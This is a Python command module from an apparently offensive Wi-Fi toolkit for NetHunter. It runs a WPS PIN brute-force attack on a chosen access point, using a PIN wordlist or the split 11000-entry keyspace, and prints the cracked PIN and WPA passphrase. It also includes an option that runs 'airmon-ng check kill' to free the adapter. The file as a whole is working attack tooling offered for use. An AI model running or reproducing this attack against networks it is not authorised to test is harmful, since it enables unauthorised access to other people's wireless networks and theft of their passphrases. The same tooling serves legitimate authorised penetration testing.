"""WPS PIN brute-force attack command.

Launches an in-house WPS PIN attack against a target AP.  Requires monitor
mode and injection capability (e.g. an ath9k USB adapter on NetHunter).

Usage::

    atwa-nh wps-attack --iface wlan1 --bssid aa:bb:cc:dd:ee:ff --duration 120
"""

from __future__ import annotations

import argparse
import shutil
import subprocess
import sys
from collections.abc import Iterator
from contextlib import AbstractContextManager, contextmanager, nullcontext

from ..radio import Capability
from ..wps import run_wps_attack, validate_pin
from ._common import resolve_capability


def _free_interface() -> None:
    """Stop processes that would fight wpa_supplicant for the adapter.

    Only called with the explicit ``--free-interface`` opt-in: airmon-ng kills
    every matching wpa_supplicant, including Android's own process for wlan0.
    """
    try:
        subprocess.run(
            ["airmon-ng", "check", "kill"],
            check=False, capture_output=True, timeout=20,
        )
    except (OSError, subprocess.SubprocessError) as exc:
        print(f"warning: airmon-ng check kill failed: {exc}", file=sys.stderr)


@contextmanager
def _managed_mode(cap: Capability) -> Iterator[Capability]:
    """Switch to managed mode for the attack, then restore the original mode."""
    from .. import radio

    original_mode = cap.current_mode
    radio.restore_managed(cap)
    try:
        yield cap
    finally:
        try:
            if original_mode == "monitor":
                radio.set_monitor(cap)
            else:
                radio.restore_managed(cap)
        except (OSError, RuntimeError) as exc:
            print(
                f"warning: could not restore {cap.iface} to {original_mode}: {exc}",
                file=sys.stderr,
            )


def _load_pins(path: str) -> list[str]:
    pins: list[str] = []
    with open(path, encoding="utf-8") as handle:
        for line in handle:
            pin = line.strip()
            if pin and validate_pin(pin):
                pins.append(pin)
    return pins


def main(args: argparse.Namespace) -> int:
    cap = resolve_capability(args)
    engine = getattr(args, "engine", "supplicant")

    if engine == "inhouse" and not cap.can_inject:
        print(
            f"error: {cap.iface} cannot inject frames (in-house WPS attack requires injection)",
            file=sys.stderr,
        )
        return 1

    pins: list[str] | None = None
    if getattr(args, "pins", None):
        pins = _load_pins(args.pins)
        if not pins:
            print(f"error: no valid PINs found in {args.pins}", file=sys.stderr)
            return 1
    else:
        pins = None  # keyspace mode: default/derived PINs, then the 11000 split
        print(
            "[info] no wordlist: using the two-phase 11000-entry keyspace "
            "(default PINs first, then first-half then second-half)",
            file=sys.stderr,
        )

    from ..capture import local_mac

    try:
        src_mac = local_mac(cap.iface)
    except OSError:
        src_mac = "00:00:00:00:00:00"  # supplicant reads its own MAC
        if engine == "inhouse":
            print(f"error: cannot read MAC for {cap.iface}", file=sys.stderr)
            return 1

    free_interface = getattr(args, "free_interface", False)
    if free_interface and shutil.which("airmon-ng") is None:
        print("error: airmon-ng is required with --free-interface", file=sys.stderr)
        return 1
    if free_interface:
        print(
            "[warning] --free-interface runs airmon-ng check kill; this can stop "
            "Android's own wpa_supplicant and drop the phone's Wi-Fi",
            file=sys.stderr,
        )
        _free_interface()

    mode_ctx: AbstractContextManager[Capability]
    if engine == "supplicant":
        print(
            "[info] engine=supplicant: driving wpa_supplicant WPS_REG "
            "(association/EAP/crypto handled by the OS supplicant)",
            file=sys.stderr,
        )
        mode_ctx = _managed_mode(cap)
    else:
        print(
            "[experimental] engine=inhouse: monitor-mode transport is "
            "driver-dependent and unverified; crypto core is tested",
            file=sys.stderr,
        )
        mode_ctx = nullcontext(cap)
    scope = f"{len(pins)} PIN(s)" if pins is not None else "keyspace"
    print(
        f"[info] attacking {args.bssid} on {cap.iface} ({scope}, {args.duration:.0f}s)",
        file=sys.stderr,
    )

    def progress(message: str) -> None:
        print(message, file=sys.stderr, flush=True)

    try:
        with mode_ctx:
            channel = getattr(args, "channel", None)
            if engine == "inhouse" and channel is not None:
                from .. import radio

                radio.set_channel(cap, channel)
            result = run_wps_attack(
                bssid=args.bssid,
                src_mac=src_mac,
                iface=cap.iface,
                pins=pins,
                duration=args.duration,
                on_progress=progress,
                engine=engine,
                delay=getattr(args, "delay", 1.0),
            )
    except (OSError, RuntimeError) as exc:
        print(f"error: WPS attack failed: {exc}", file=sys.stderr)
        return 1

    for msg in result.messages:
        print(f"[info] {msg}", file=sys.stderr)

    if result.pin:
        print(f"CRACKED: WPS PIN = {result.pin}")
        if result.passphrase:
            print(f"CRACKED: WPA passphrase = {result.passphrase}")
        return 0
    print("WPS attack completed: no PIN found", file=sys.stderr)
    return 1
